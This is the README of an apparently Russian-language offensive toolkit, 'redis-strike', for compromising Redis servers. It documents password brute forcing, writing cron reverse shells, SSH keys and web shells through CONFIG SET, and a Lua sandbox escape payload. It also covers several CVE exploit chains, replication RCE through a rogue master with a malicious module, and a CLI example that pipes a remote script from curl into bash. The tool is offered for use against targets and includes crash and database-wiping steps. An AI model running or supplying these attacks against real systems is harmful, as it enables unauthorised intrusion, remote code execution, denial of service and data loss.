# redis-strike

Интерактивный набор для тестирования Redis: подбор пароля, запись файлов,
Lua-RCE, RediShell (CVE-2025-49844), HyperLogLog PoC (CVE-2025-32023),
stream NACK double free (CVE-2026-66373) и replication RCE с загрузкой модуля.

Python 3.8+, основная часть — только стандартная библиотека. Для
replication-вектора нужен `gcc` на машине атакующего (набор сам собирает
`module/exp.so`). Для RediShell набор создаёт venv и ставит `redis` +
`iced-x86` из `exploits/wheels` (офлайн), с откатом на PyPI.

## Запуск

```bash
git clone https://github.com/Ssss4562/redis-strike
cd redis-strike
python3 redis_strike.py
```

Дальше меню:

```
0) подключиться / сменить цель     # IP, порт, ACL-логин, пароль
1) информация и проверка векторов
2) cron -> reverse shell / beacon
3) SSH authorized_keys
4) веб-шелл
5) CVE-2022-0543 (Lua RCE)
6) replication RCE (MODULE LOAD)
7) подбор пароля
8) произвольная Redis-команда
9) автопрогон
10) CVE-2025-49844 (RediShell, Lua UAF)
11) CVE-2025-32023 (HyperLogLog OOB PoC)
12) CVE-2024-31449 (bit.tohex DoS)
13) CVE-2026-66373 (stream NACK double free)
q) выход
```

Пароль вводится скрыто (`getpass`), пустой ввод — подключение без пароля.
Если пароль неизвестен, в меню подключения можно сразу запустить подбор.
Пункт «информация» печатает CVE-матрицу под версию цели.

## CLI

```bash
# проверка доступа, конфигурации и CVE-матрицы
python3 redis_strike.py --host 10.0.0.5 --port 6379 --password secret --info

# подбор пароля (встроенный список или словарь)
python3 redis_strike.py --host 10.0.0.5 --brute
python3 redis_strike.py --host 10.0.0.5 --brute /path/to/wordlist.txt

# CVE-2022-0543
python3 redis_strike.py --host 10.0.0.5 --password secret --lua "id"

# CVE-2025-49844 (без CMD — интерактивный выбор команды/reverse shell)
python3 redis_strike.py --host 10.0.0.5 --password secret --redishell "id"
python3 redis_strike.py --host 10.0.0.5 --password secret --redishell

# CVE-2025-32023 (краш-примитив)
python3 redis_strike.py --host 10.0.0.5 --password secret --hll

# CVE-2024-31449 (DoS, bit.tohex)
python3 redis_strike.py --host 10.0.0.5 --password secret --bit

# CVE-2026-66373 (Redis 6.2.11, stream NACK double free)
python3 redis_strike.py --host 10.0.0.5 --password secret --stream-dry
python3 redis_strike.py --host 10.0.0.5 --password secret --stream "id"

# снять offsets с копии бинаря и libc целевой сборки
python3 redis_strike.py --host 10.0.0.5 --password secret \
  --stream-calibrate ./redis-server ./libc.so.6

# скачать официальный образ и снять профиль автоматически
python3 redis_strike.py --host 10.0.0.5 --stream-fetch 6.0.20

# cron с произвольной командой
python3 redis_strike.py --host 10.0.0.5 --cron "curl http://10.0.0.1/x.sh | bash"

# replication RCE (Redis 4.0–5.0.14)
python3 redis_strike.py --host 10.0.0.5 --password secret --lhost 10.0.0.1 --replicate
```

## Векторы

| Вектор | Условия | Результат |
|---|---|---|
| CVE-2025-49844 (RediShell) | Redis с Lua, публичный PoC — точные сборки `redis:8.2.1-alpine` / `8.2.1-bookworm` x86-64, доступен `EVAL` | RCE, команда или reverse shell |
| CVE-2025-32023 | Redis >= 2.8 до 6.2.19 / 7.2.10 / 7.4.5 / 8.0.3; доступен `PFCOUNT` | OOB-запись, краш/повреждение памяти |
| CVE-2024-31449 | Redis до 6.2.16 / 7.2.6 / 7.4.1; доступен `EVAL` | stack overflow в `bit.tohex`, DoS |
| CVE-2026-66373 | Redis 5.0–8.7 с потоками; offsets из профиля по `redis_build_id` | double free в stream NACK, RCE |
| CVE-2022-0543 | Redis из Debian/Ubuntu-пакета с системной `liblua5.1`, доступен `EVAL` | RCE от пользователя redis |
| Replication RCE | Redis 4.0–5.0.14, доступны `SLAVEOF`, `CONFIG SET`, `MODULE LOAD` | RCE, команды `system.exec` / `system.rev` |
| File write -> cron | доступен `CONFIG SET dir/dbfilename`, процесс redis запущен от root | reverse shell по расписанию |
| File write -> SSH | доступен `CONFIG SET`, существует `/root/.ssh` | вход по ключу |
| File write -> web shell | доступен `CONFIG SET`, известен webroot | HTTP-шелл |
| Brute force | есть `requirepass` / ACL | подбор по словарю |
| CVE-2015-4335 | Redis < 2.8.21 / 3.0.2, доступен `EVAL` | детект загрузки Lua-байткода |

### CVE-2025-49844 (RediShell)

Use-after-free в Lua-интерпретаторе Redis. PoC подбирает адреса, собирает
JOP-цепочку и исполняет shellcode. В набор встроен публичный PoC saneki
(`exploits/cve_2025_49844`) с поддержкой двух точных сборок Redis 8.2.1;
на других сборках PoC не находит совпадение по `redis_build_id` и
завершается ошибкой — это ограничение PoC, а не набора.

Для Redis 5.0.10 (и вообще 4.0–5.0.14) рабочий путь — replication RCE
(пункт 6): `SLAVEOF` + `MODULE LOAD`. Для 6/7 без точной сборки RediShell
остаются CVE-2022-0543, HLL и bit.tohex PoC.

```bash
python3 redis_strike.py --host 127.0.0.1 --port 6379 --redishell "id"
```

Reverse shell запускается из интерактивного меню (пункт 10 -> режим 2).
Зависимости ставятся автоматически в `exploits/.venv`:
`exploits/.venv/bin/pip install redis iced-x86`.

### CVE-2025-32023 (HyperLogLog)

Malformed sparse HLL с переполнением `int i` в `hllMerge`; `PFCOUNT` двумя
одинаковыми ключами triggers OOB-запись. Это именно PoC примитива: на
уязвимой сборке процесс падает, на пропатченной отвечает
`INVALIDOBJ Corrupted HLL object detected`. Полноценный RCE требует бинарь
`redis-server` цели и отдельной работы с heap — в набор не входит.

Патчи: 6.2.19, 7.2.10, 7.4.5, 8.0.3. Дистрибутивы (например, Ubuntu
7.0.15) могут иметь бэкпорт фикса — версия в `INFO` тогда врёт, а PoC
получает `INVALIDOBJ` вместо краша.

### CVE-2024-31449 (bit.tohex)

`bit.tohex(65535, -2147483648)`: INT32_MIN не превращается в положительное
число, обходит проверку `n > 8`, и цикл пишет за границу `char buf[8]`.
На уязвимой сборке — stack overflow и падение процесса; на пропатченной
(6.2.16 / 7.2.6 / 7.4.1) возвращается нормальный результат.

```bash
python3 redis_strike.py --host 127.0.0.1 --port 6379 --bit
```

### CVE-2026-66373 (stream NACK double free)

`RESTORE` не копирует `streamNACK` для каждого consumer: два consumer в
одной consumer group делят один NACK. `XGROUP DELCONSUMER` освобождает
его первый раз, PEL второго consumer оставляет висячий указатель.
Дальше — reclaim 24-байтного чанка ключом, произвольное чтение через
`XPENDING`, второй double free, подмена `dictEntry`, утечка libc из GOT,
и `dictType->hashFunction = system()`. Финальный `GET` строки-команды
исполняет её через `system()`.

Цепочка снимает свой мусор и восстанавливает `dictType`, цель после
запуска отвечает на `PING`. Один чистый запуск на boot — повторный
отказывает, пока инстанс не перезапущен.

Встроенные offsets — только для `redis:6.2.6-v6` (Redis 6.2.11,
build `96755008bc30dc8c`, glibc 2.31) и `redis:6.0.20` (build
`dbdcb1f5eaf1bc2`, glibc 2.28). Оба профиля лежат в
`exploits/cve_2026_66373/profiles/` и подхватываются по `redis_build_id`
из `INFO`.

Если цель крутится в официальном образе, бинарь качается сам:

```bash
python3 redis_strike.py --host 127.0.0.1 --port 6379 --stream-fetch 6.0.20
```

`fetch_build.py` тянет `library/redis:<tag>` из Docker Hub через registry
API (docker не нужен), вытаскивает `redis-server` и `libc`, сверяет
`build id` с целью. Совпал — профиль сохраняется; не совпал — скажет, что
сборка другая, и не станет гадать. Внутри пункта 13 тег спрашивается, если
профиля нет: `Enter` — перейти к локальному бинарю.

Для цели, собранной не из официального образа, нужен её `redis-server` и
`libc.so.6`:

```bash
python3 redis_strike.py --host 127.0.0.1 --port 6379 --password exploitme \
  --stream-calibrate /path/to/redis-server /path/to/libc.so.6
```

Вручную: `cd exploits/cve_2026_66373 && ./calibrate.sh <redis-server> <libc.so.6>`.

Скрипт не запускает бинарь — только `nm`, `objdump`, `readelf`, поэтому
библиотеки цели должны лежать рядом файлами. Первый прогон на новой
сборке лучше делать с `--stream-dry`: цепочка дойдёт до точки poison и
откатится, память не тронет.

```bash
python3 redis_strike.py --host 127.0.0.1 --port 6379 --password exploitme --stream-dry
python3 redis_strike.py --host 127.0.0.1 --port 6379 --password exploitme --stream "id"
```

Зависимостей нет: PoC использует только стандартную библиотеку Python,
CRC64 для RDB считается на чистом Python.

### CVE-2022-0543

Песочница Lua в Debian/Ubuntu-сборках Redis оставляет `package.loadlib`.
Загружаем системную `liblua5.1`, берём из неё `io` и выполняем команду:

```
EVAL 'local l=package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0","luaopen_io")
local io=l(); local f=io.popen("id","r"); return f:read("*a")' 0
```

Набор перебирает типовые пути для x86_64, aarch64, armhf, i386.
Если в сборке включён strict lua, `package` недоступен — пункт «информация»
покажет `package/loadlib (0543)   нет (strict lua)`, и в матрице
CVE-2022-0543 будет `нет (strict lua)` вместо `проверить`.

### cron и beacon

Пункт 2 умеет два режима:

1. **reverse shell** — нужен `LHOST`, доступный с цели.
2. **beacon в Redis** — cron пишет ключ обратно в Redis самой цели
   (`redis-cli` или `/dev/tcp`), инструмент ждёт его до 75 секунд.
   Работает без слушателя, NAT и проброса портов.

Beacon отвечает на главный вопрос честно: файл записан — но жив ли cron.
В контейнерах официального образа `/etc/cron.d` и `/var/spool/cron`
обычно отсутствуют, и тогда инструмент прямо говорит, что вектор мёртв,
вместо ложного «готово».

Если `LHOST` попадает в fake-IP диапазон VPN (`198.18.0.0/15`), CGNAT
(`100.64.0.0/10`) или link-local, набор предупредит и попросит внешний
адрес: по такому адресу цель до нас не дозвонится.

### Replication RCE

1. `CONFIG SET dbfilename exp.so`
2. `SLAVEOF <lhost> <lport>` — цель подключается к встроенному rogue master
3. rogue master отвечает `+FULLRESYNC` и отдаёт `exp.so` как RDB-дамп
4. цель сохраняет файл в `dir/exp.so` и падает на разборе RDB
5. `MODULE LOAD /path/to/dir/exp.so`
6. `system.exec "id"` / `system.rev ip port`

Модуль (`module/exp.c`) регистрирует две команды:

* `system.exec <cmd>` — выполнить shell-команду, вернуть stdout+stderr
* `system.rev <ip> <port>` — отправить reverse shell и вернуться сразу

Модуль компилируется под архитектуру машины атакующего. Если цель на другой
архитектуре, укажи готовый `.so` через `--module /path/exp.so`.

### Ограничения версий

* Redis 2.8/3.x — модулей нет (`MODULE` появился в 4.0). Работают cron,
  SSH и (теоретически) Lua bytecode escape; набор проверяет загрузку
  байткода и показывает статус CVE-2015-4335.
* Redis 4.0–5.0.14 — replication RCE работает.
* Redis >= 6.0 — загрузчик модуля требует x-бит у файла, а RDB-файл
  создаётся с режимом 0644. Replication-вектор закрыт; используй
  cron/SSH, CVE-2022-0543 или CVE-2025-49844.
* Redis 7 — `CONFIG SET dir`, `dbfilename` и `MODULE` закрыты по умолчанию
  (`enable-protected-configs no`, `enable-module-command no`). Набор
  показывает это в пункте «информация» и не делает вид, что вектор сработал.

## Структура

```
redis-strike/
├── redis_strike.py        # основной инструмент
├── module/
│   ├── exp.c              # исходник Redis-модуля
│   ├── redismodule.h      # заголовок API
│   └── exp.so             # собирается автоматически
├── exploits/
│   ├── cve_2025_49844/    # RediShell PoC (saneki), MIT
│   ├── cve_2026_66373/    # stream NACK double free PoC
│   │   ├── profiles/      # offsets по build id (6.2.11, 6.0.20)
│   │   └── fetch_build.py # вытянуть redis-server из Docker Hub
│   ├── wheels/            # redis + iced-x86 для офлайн-установки
│   └── .venv/             # создаётся при первом запуске RediShell
├── loot/                  # выгрузка (info, сгенерированные ключи)
└── README.md
```

## Практические замечания

* Replication-вектор очищает базу цели: RDB не парсится, `emptyDb` уже
  выполнен. Инструмент предупреждает перед запуском.
* RediShell исполняет shellcode в процессе redis; после успеха процесс
  остаётся живым, но память повреждена — не рассчитывай на стабильность.
* HLL PoC роняет процесс на уязвимой сборке. Это ожидаемый результат,
  не побочный эффект.
* CVE-2026-66373 оставляет в базе инертный мусор (`k001`, `BUF`,
  `streamkey*`) и требует свежего инстанса для повторного запуска.
  stdout команды уходит в процесс redis — для вывода пиши в файл или
  запускай reverse shell.
* cron-файл создаётся с режимом 0644; для `/etc/cron.d` это нормально, для
  spool-каталогов cron проверяет владельца и права.
* cron от имени root сработает только если процесс redis запущен от root.
* Веб-шелл пишется в стандартные webroot-ы; если сайт в другом месте,
  укажи путь вручную.
* Для SSH-вектора нужен существующий каталог `.ssh`; набор пишет
  `authorized_keys` в `/root/.ssh`, `/home/redis/.ssh`, `/var/lib/redis/.ssh`,
  `/home/ubuntu/.ssh`.
* Пароль и логин можно передать флагами `--password` / `--username`.
